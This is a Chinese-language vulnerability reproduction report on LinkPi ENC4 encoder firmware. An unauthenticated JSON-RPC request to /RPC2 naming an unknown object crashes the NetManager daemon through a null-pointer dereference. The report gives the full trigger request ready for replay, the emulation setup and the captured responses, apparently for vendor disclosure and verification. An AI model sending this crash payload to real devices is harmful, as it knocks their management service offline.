# VULN-jsonrpc-null-deref-netmanager-dos —— LinkPi ENC4 (SS528V100) 20260930 JSON-RPC daemon 空指针解引用（`/RPC2` 未认证请求未知对象 → `/link/bin/NetManager` SIGSEGV，管理面 DoS）（复现报告）

## 1. 结论

**复现结果：PASS**

- 目标：LinkPi ENC4（SigmaStar SS528V100，aarch64），固件 build **20260930**
  （镜像 digest：`sha256:63211e5d9cbbd1061363c4e3ef610434c6fa87849c8a354d392dc55ae788ef86`）
- 组件：`/link/bin/NetManager`（aarch64 Qt/自研 `JsonRPCServer`，nginx `/RPC2` 反代 127.0.0.1:6002）
- 根因：
  - `libLinkBase.so.1.0.0` 的 `JsonRPCServer::call` 在 method 名未找到对象/方法的分支把结果指针写 0，随后对空指针解引用 → SIGSEGV。
  - nginx `/RPC2` 暴露在 80 端口且不做鉴权。
  - 与 Monitor 入口（`VULN-jsonrpc-null-deref-dos`，`/RPC6`）是同一个 `libLinkBase` 缺陷的两条入口；本条登记 NetManager（`/RPC2`）入口。
- 触发：未认证 `POST /RPC2`，JSON-RPC method 为未知对象（如 `rpcz_xxxx.no_such_method`）→ `/link/bin/NetManager` 崩溃；之后同一 method 与基线 `net.getState` 请求返回 502。
- 可观察现象（实测）：
  - 基线：`net.getState` → 200 JSON-RPC result（NetManager 注册了 `net` 对象；result 含 `gw`/`interface` 等）。
  - 对照：`net.no_such_function_zz` → 200 JSON-RPC result null（已知对象 + 未知函数不崩）。
  - 触发后：`net.getState` 再请求返回 502（daemon 已崩，容器内没有 app.sh 守护循环）；`/dashboard.php` 触发前后均 302。
- 证据：`evidence/VULN-jsonrpc-null-deref-netmanager-dos.pcap`（80 帧，sha256 `ba218d290ef6eeaac6115ac1b370be8fc0068b7002288863d7a02c34204f8c3b`）、`poc/VULN-jsonrpc-null-deref-netmanager-dos.py`、本报告
- 估计严重度：7.5（CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:N/I:N/A:H）

## 2. 前置条件与边界

- 前置条件：目标 daemon 必须处于运行状态（真机由 init.sh/app.sh 拉起；出厂默认运行 NetManager）。
- 本实验容器内：镜像只起 php-fpm 与 nginx，用 docker exec 手工按固件方式启动 NetManager（`. /etc/profile; /link/bin/NetManager`，aarch64 原生运行）。
- 不覆盖：其他 RPC 后端（`/RPC`→6001 Encoder、`/RPC3`→6003 PortCtrl、`/RPC4`→6004 mqtt、`/RPC5`→7010 PTZ、`/RPC7`→7030 OLED、`/RPC8`→7040 Logger、`/RPC9`→7050）未逐个测；真机 `app.sh` 的 `start_monitor` 循环每 3 秒拉起默认程序（含 NetManager）造成的约 3 秒恢复窗口未实测。
- 与已交付条目的关系：本交付 `VULN-jsonrpc-null-deref-dos` 是同一 `libLinkBase` 缺陷的 Monitor（`/RPC6`）入口；本条登记 NetManager（`/RPC2`）入口，两入口独立。
- 不依赖登录会话/凭据（除非本条另述）；不能从容器外直接访问 php-fpm（只听容器内 127.0.0.1:9000）。

## 3. 复现环境

- **固件**：`rootfs-enc4-20260930.zip`（192,648,210 字节，与 HTTP Content-Length 一致，
  下载于 2026-12-20，来源 `http://help.linkpi.cn:5735/upgrade/SS528/rootfs/rootfs-enc4-20260930.zip`）
  - zip sha256：`f4404a049c05318af44ac98a3f813df9ef59adc0034cebc22698b7ff52f44115`
  - 包内（`unzip -l`）除 `rootfs.ext4` 外还有 `kernel`（11,984,568 字节，sha256
    `fe2f2c6d9a82595f4436c639ceac771554336d886b0adf119866ed810d36dbdc`）、`u-boot.bin`
    （578,320 字节，sha256 `289381c25e55f736f3e68767badecd94b3fd02a040e2cde3454a3e375ac93c95`）、
    `record.ext4`（104,797,676 字节，sha256 `3e2e2b8bd76c19cc75bcf25b5643d9c8685adb18159fb4201ff854017d9b998d`）、
    `config`、`lcd.bin`、`logo.bin`、`logo.jpg`、`oled_update.bin`、`update.bin`、`update.jpg`
  - `rootfs.ext4`：392,808,408 字节，**Android sparse image v1.0**（magic `0xED26FF3A`），sha256
    `6e7d649300518a4f7fc7336d0f90694a5e0c272d2a9b6644485f0c5179bfbd2b`（块 4096 × 256000 块 → raw 1000 MiB）
  - 解 sparse：纯 Python 流式转换（`tools/sparse_to_raw.py`）→ raw ext4 1,048,576,000 字节，
    sha256 `4132f2dd61f02c60f8a8b93c55a49fc5ce6272f3fcc92cc968a255680eaeb3c3`
  - 抽文件：`debugfs -R "rdump /" <raw> <dir>`（e2fsprogs 1.47.4；macOS 上 chown 被忽略，
    权限位保留；`var/run/crond.reboot` 原 inode 模式为 000，chmod 644 以便 docker build 读取）
  - 架构：**aarch64**（`/lib` 下 glibc 2.29；`/link/bin/NetManager` 等为 ARM aarch64 ELF，
    `/bin/busybox` 为动态链接 aarch64）
  - Web 栈（厂商原样）：nginx 1.22.1 + nginx-http-flv-module 1.2.4（内部 8888 的 `/stat` XML
    `<nginx_http_flv_version>1.2.4</nginx_http_flv_version>`，built May 19 2023），php-fpm 8.0.28
    （`-R` root，127.0.0.1:9000），webroot `/link/webflex`，nginx `/config/` alias → `/link/config/`，
    `/RPC`…`/RPC9` 反代到 127.0.0.1:6001/6002/6003/6004/7010/7020/7030/7040/7050
- **镜像**：`linkpi-enc4-ss528:20260930`（完整镜像名带配置的 image_prefix，MANIFEST 中为脱敏 tag）
  - 镜像 digest：`sha256:63211e5d9cbbd1061363c4e3ef610434c6fa87849c8a354d392dc55ae788ef86`
  - `FROM scratch`，根为厂商 ext4 rootfs 原样文件（未替换厂商二进制/配置）；
    `docker run -itdP <image>` 契约：仅 EXPOSE 80/tcp，宿主机随机端口，入口/健康检查用
    `/hostbin/busybox`（aarch64 静态）。
  - 入口 `/entry.sh`（`/hostbin/busybox sh /entry.sh`）：
    1. 建厂商 `init/filesystem.sh` 会建的运行目录（`/tmp/log /tmp/snap /tmp/hls /var/run
       /var/log /var/empty /var/spool/cron/crontabs /root/usb /usr/nginx/logs /usr/php/run`）；
    2. `$QEMU /usr/php/sbin/php-fpm -R -p /usr/php -c /usr/php/etc/php.ini`（与 `service.sh` 一致）；
    3. 厂商 `/usr/nginx/sbin/nginx` 与 `/usr/php/sbin/php-fpm` 均为 UPX 3.94 加壳，在本机
       （Apple-silicon macOS 的 linux/arm64 Docker VM）原生执行会 SIGILL，因此由
       `/qemu-aarch64-static` 运行。入口先把厂商 nginx 改名为 `nginx.vendor`，在
       `/usr/nginx/sbin/nginx` 放 3 行 shim（`exec /qemu-aarch64-static /usr/nginx/sbin/nginx.vendor "$@"`）
       —— 这样 PHP 里 `exec('/usr/nginx/sbin/nginx -p /usr/nginx -s reload')` 这类同架构 execve
       也会跑通（`VULN-relay-rtmpconf-execpull-rce` 依赖它）。厂商二进制本身未改；
    4. 起 nginx、轮询端口就绪后 `tail -f /dev/null`。
  - 健康检查 `/healthcheck.sh`（interval 5s，start-period 60s）：`/hostbin/busybox wget -S -O /dev/null
    http://127.0.0.1/login.php` 并要求响应行 `HTTP/1.1 200`（不是只看端口；`verify-image.sh` 实测：
    `/login.php` 200、9,132 字节、title `LinkPi`）。
  - 未启动的服务：vendor `/link/shell/init.sh` / `app.sh` 不在入口里跑（与 ENC1 / ENC4S 交付一致）。
    未启动的 vendor daemon 由 PoC 在容器内按 `init.sh` 的启动方式手工拉起（`docker exec -d … /link/bin/NetManager`）；
    依赖 `app.sh` / `gpio.sh` / `update.sh` 的条目（rtty/onvif/gpio/update），PoC 在写入配置后由容器内
    `docker exec`（或等待 watcher）执行对应脚本。
- **与 ENC4S（SS524V100，本交付的迁移来源）的差异**：
  1. 芯片不同：SS528V100 / aarch64 / glibc 2.29（ENC4S 为 SS524V100 / ARM32 EABI5 / uClibc）；
     rootfs 同为 Android sparse ext4、raw 1000 MiB；
  2. `/link/webflex`（78 个 PHP）、`/usr/nginx/conf/web.conf`、`/link/shell`（除 `cron.sh`、
     `init/chip.sh` 外）与 ENC4S **逐字节一致**（`/link/webflex/link/relay.php` md5
     `49679cccf6860c9d75e3e23e1c1381e7`）→ Web 层 20 条 VULN 根因原样存在；
  3. 板级配置：`hardware.json` fac=`ENC4_SS528`、model=`ENC4`、chip=`SS528V100`，4 路 HDMI 输入
     （HDMI-A..D），`gpio.type=sysfs`、`gpio.name=gpio25_1`、`gpio.index=201`、
     `gpio.mux=bspmm 0x010FF0048 0x1000`；`group.json` type=`ENC4SP`；`version.json`
     sys=`5.4.0 build 20260930`；
  4. BusyBox 同为 **v1.31.1**（SS528 构建 2023-01-30）——`tar` 拒绝 tar 里的 symlink 成员；
  5. `/link/bin/Monitor` 存在（`app.sh` 的 `mk_mon_monitor` 对 `SS528V100` 不跳过）→
     `VULN-jsonrpc-null-deref-dos` 可复现；
  6. 其余 daemon 集合：Encoder/Logger/Monitor/NetManager/OLED/PTZ/PortCtrl/Scriptor/TFT +
     mqtt/sls/frpc/rtc + avahi/dbus + onvif（onvif_srvd / wsdd）；
  7. rootfs 还带其它同芯片机型的 fac 目录（`/link/fac/{C528V100,ENC2_SS528,ENC2V3,ENC4_SS528,ENC4SP,ENC5V2,ENC8}`），
     同一 rootfs 包被 SS528 系列机型共用。
- **与真实设备的差异**：设备内核/驱动/视频采集未启动，仅用户态 Web 栈；`192.168.88.88` 别名未复刻；
  容器内未还原 uid/gid（全部 root 运行，不影响）；未启动的 vendor daemon 在各条报告 §4 用 `docker exec`
  按 `init.sh`/`app.sh` 的方式临时拉起（见该条说明）。

- 本轮改动：无镜像改动；用 docker exec 手工启动 NetManager（aarch64 原生运行，等价真机 init.sh 的 `/link/bin/NetManager &`）。

## 4. 复现步骤（可重跑）

```bash
docker run -itdP --name linkpi_enc4_ss528_20260930 linkpi-enc4-ss528:20260930
PORT=$(docker port linkpi_enc4_ss528_20260930 80/tcp | sed 's/.*://')
# 等 nginx/php 就绪：curl --noproxy '*' -s -o /dev/null -w '%{http_code}' http://127.0.0.1:$PORT/login.php -> 200
docker exec -d linkpi_enc4_ss528_20260930 /hostbin/busybox sh -c '. /etc/profile; /link/bin/NetManager > /tmp/netmgr.log 2>&1'
# 等 /RPC2 net.getState 返回 200 后再运行 PoC
bash $KIT/scripts/repro-verify.sh poc/VULN-jsonrpc-null-deref-netmanager-dos.py \
    --target "http://127.0.0.1:$PORT" --cve VULN-jsonrpc-null-deref-netmanager-dos \
    --capture-port "$PORT" --iface lo0 --timeout 120 --project . --force
# 末行 REPRO_VERIFY: PASS
```

PoC 请求序列（本次运行经 nginx 发布端口实测；`frames` 为 PCAP 帧号）：

| 帧 | 方法/路径 | 状态 | 响应体长度 |
|---|---|---|---|
| 6 | `POST /RPC2` | 200 | 3424 |
| 20 | `POST /RPC2` | 200 | 58 |
| 33 | `GET /dashboard.php` | 302 |  |
| 46 | `POST /RPC2` | 502 | 157 |
| 60 | `POST /RPC2` | 502 | 157 |
| 73 | `GET /dashboard.php` | 302 |  |

## 关键步骤 HTTP 报文

以下报文取自本次复现的抓包（抓包文件见 §5）；`Host` 已改为设备占位地址 `192.168.1.20`（原抓包为 `127.0.0.1:<随机端口>`），其余请求行、请求头与 body 均与 PoC 实际发出的字节一致（body 逐字节相同；`X-Repro-Nonce` 为本次运行的 nonce）。可直接粘贴进 Burp Repeater / Proxy 的 Raw 编辑器重放。

### 第 1 步：基线：未认证 `POST /RPC2` `net.getState` → HTTP 200（NetManager 存活，JSON-RPC 正常应答）

```http
POST /RPC2 HTTP/1.1
Accept-Encoding: identity
Content-Length: 67
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
Content-Type: application/json
X-Repro-Nonce: RV-9c40c48054334c29460d7d42
Connection: close

{"id": 1, "jsonrpc": "2.0", "method": "net.getState", "params": []}
```

**关键响应**：

```http
HTTP/1.1 200 OK
Content-Type: application/json

{
    "id": 1,
    "jsonrpc": "2.0",
    "result": {
        "gw": "eth0",
        "interface": {
            "erspan0": {
                "dev": "erspan0",
                "dns": "",
                "gw": "",
                "ip": "",
                "ipv6": [
                ],
                "linkup": false,
      …
```

### 第 2 步：对照：`POST /RPC2` 已注册对象 + 未知函数 `net.no_such_function_zz` → HTTP 200（分发器对未知函数正常返回，不崩）

```http
POST /RPC2 HTTP/1.1
Accept-Encoding: identity
Content-Length: 78
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
Content-Type: application/json
X-Repro-Nonce: RV-9c40c48054334c29460d7d42
Connection: close

{"id": 1, "jsonrpc": "2.0", "method": "net.no_such_function_zz", "params": []}
```

**关键响应**：

```http
HTTP/1.1 200 OK
Content-Type: application/json

{
    "id": 1,
    "jsonrpc": "2.0",
    "result": null
}
```

### 第 3 步：对照：`GET /dashboard.php` → 302 `/login.php`（Web UI 有会话门）

```http
GET /dashboard.php HTTP/1.1
Accept-Encoding: identity
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
X-Repro-Nonce: RV-9c40c48054334c29460d7d42
Connection: close
```

**关键响应**：

```http
HTTP/1.1 302 Found
Content-Type: text/html; charset=UTF-8
Set-Cookie: PHPSESSID=1a404730504cee5bf8a177df88264866; path=/
Location: /login.php
```

### 第 4 步：触发：未认证 `POST /RPC2`，方法名的对象前缀是未注册对象 `rpcz_<hex>.no_such_method` → 502（`/link/bin/NetManager` 在 `JsonRPCServer::call` 空指针崩溃）

```http
POST /RPC2 HTTP/1.1
Accept-Encoding: identity
Content-Length: 83
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
Content-Type: application/json
X-Repro-Nonce: RV-9c40c48054334c29460d7d42
Connection: close

{"id": 1, "jsonrpc": "2.0", "method": "rpcz_d48f9b78.no_such_method", "params": []}
```

**关键响应**：

```http
HTTP/1.1 502 Bad Gateway
Content-Type: text/html

<html>
<head><title>502 Bad Gateway</title></head>
<body>
<center><h1>502 Bad Gateway</h1></center>
<hr><center>nginx/1.22.1</center>
</body>
</html>
```

### 第 5 步：验证：再发 `net.getState` → 仍 502（daemon 已退出，没有自行恢复）

```http
POST /RPC2 HTTP/1.1
Accept-Encoding: identity
Content-Length: 67
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
Content-Type: application/json
X-Repro-Nonce: RV-9c40c48054334c29460d7d42
Connection: close

{"id": 1, "jsonrpc": "2.0", "method": "net.getState", "params": []}
```

**关键响应**：

```http
HTTP/1.1 502 Bad Gateway
Content-Type: text/html

<html>
<head><title>502 Bad Gateway</title></head>
<body>
<center><h1>502 Bad Gateway</h1></center>
<hr><center>nginx/1.22.1</center>
</body>
</html>
```

### 第 6 步：对照：`GET /dashboard.php` → 仍 302（nginx + php-fpm 不受影响）

```http
GET /dashboard.php HTTP/1.1
Accept-Encoding: identity
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
X-Repro-Nonce: RV-9c40c48054334c29460d7d42
Connection: close
```

**关键响应**：

```http
HTTP/1.1 302 Found
Content-Type: text/html; charset=UTF-8
Set-Cookie: PHPSESSID=eb1e4a127e559dbd9f787d6c42969aec; path=/
Location: /login.php
```

## 5. 判定依据（证据）

- `evidence/VULN-jsonrpc-null-deref-netmanager-dos.pcap`：**80 帧**；sha256 `ba218d290ef6eeaac6115ac1b370be8fc0068b7002288863d7a02c34204f8c3b`
- nonce：`RV-9c40c48054334c29460d7d42`（MANIFEST 同名；PCAP 原始字节出现 **6** 次，即带 `X-Repro-Nonce` 的请求数）
- 抓包：iface `lo0`，filter `tcp port 57871`（宿主发布端口），状态目录 `~/.cache/vuln-repro-capture/`
- 本次 PoC 检查项（repro-verify 输出，原样）：

| 判定 | 检查项（repro-verify 解析的 PoC 输出） |
|---|---|
| PASS | `baseline: POST /RPC2 net.getState -> HTTP 200 JSON-RPC result (daemon alive): HTTP 200 body[:100]='{\n    "id": 1,\n    "jsonrpc": "2.0",\n    "result": {\n        "gw": "eth0",\n        "interface": {\n  '` |
| PASS | `control: POST /RPC2 net.no_such_function_zz -> HTTP 200 JSON-RPC result (known object, no crash): HTTP 200 body[:120]='{\n    "id": 1,\n    "jsonrpc": "2.0",\n    "result": null\n}\n'` |
| PASS | `control: GET /dashboard.php -> 302 login.php (UI is session gated): HTTP 302 Location='/login.php'` |
| PASS | `trigger: POST /RPC2 method rpcz_d48f9b78.no_such_method -> backend gone (HTTP 502): HTTP 502 body[:100]='<html>\r\n<head><title>502 Bad Gateway</title></head>\r\n<body>\r\n<center><h1>502 Bad Gateway</h1></cente'` |
| PASS | `verify: repeat net.getState after trigger -> still 502 (daemon crashed): HTTP 502 body[:100]='<html>\r\n<head><title>502 Bad Gateway</title></head>\r\n<body>\r\n<center><h1>502 Bad Gateway</h1></cente'` |
| PASS | `control: GET /dashboard.php after trigger -> still 302 (web tier unaffected): HTTP 302 Location='/login.php'` |

- 注：Docker Desktop 的端口转发使宿主侧抓包两端均为 127.0.0.1；带命令注入或文件读回的条目在 §5 检查项里给出容器侧 `/proc/net/tcp` / PHP `REMOTE_ADDR` 读回（192.168.65.1，非回环）；纯配置变更的条目（如 developerconf 一条）无此读回。

## 6. 对照与判定标准

见 §5 检查项表：对照组（无触发输入时被拒绝/文件不存在）+ 触发 + 可复核的现象（`/link/config/<probe>` 读回 `uid=0(root)`、webshell 回显，或触发前后响应体切换）。HTTP 200 不单独作为成功依据，须有业务体/落盘内容。

## 7. 没测 / 未成功的部分（如实边界）

- 其他 RPC 后端未逐个实测。
- 真机 app.sh start_monitor 每 3 秒拉起 NetManager 的恢复窗口未实测。
- **扩展检索**：本轮是多 CVE/多条目迁移轮，不满足 WORKFLOW §8.1「只给一个 CVE 种子」的扩展条件，未运行 `nvd-search.sh`（见本次会话汇总）。
- **宿主环境**：macOS（bash 3.2、无 GNU `timeout`，`preflight.sh` 的 `os`/`bash` 项必然 FAIL；构建目录内放了 `timeout` shim 供 capture 脚本调用）；docker/dumpcap/tshark 可用，动态验证由 `repro-verify.sh` 实际跑通。
- **可疑内容**：固件文件中未发现要求改变流程/泄露文件的指令性文本。

## 8. 参考

- 同交付 Monitor 入口：`REPORT-VULN-jsonrpc-null-deref-dos.md`
- 同根因已交付机型（ENC2V2 SS528）：`/Users/xuan/SEC/chat/linkpi_enc2v2_ss528_20260930/REPORT-VULN-jsonrpc-null-deref-netmanager-dos.md`
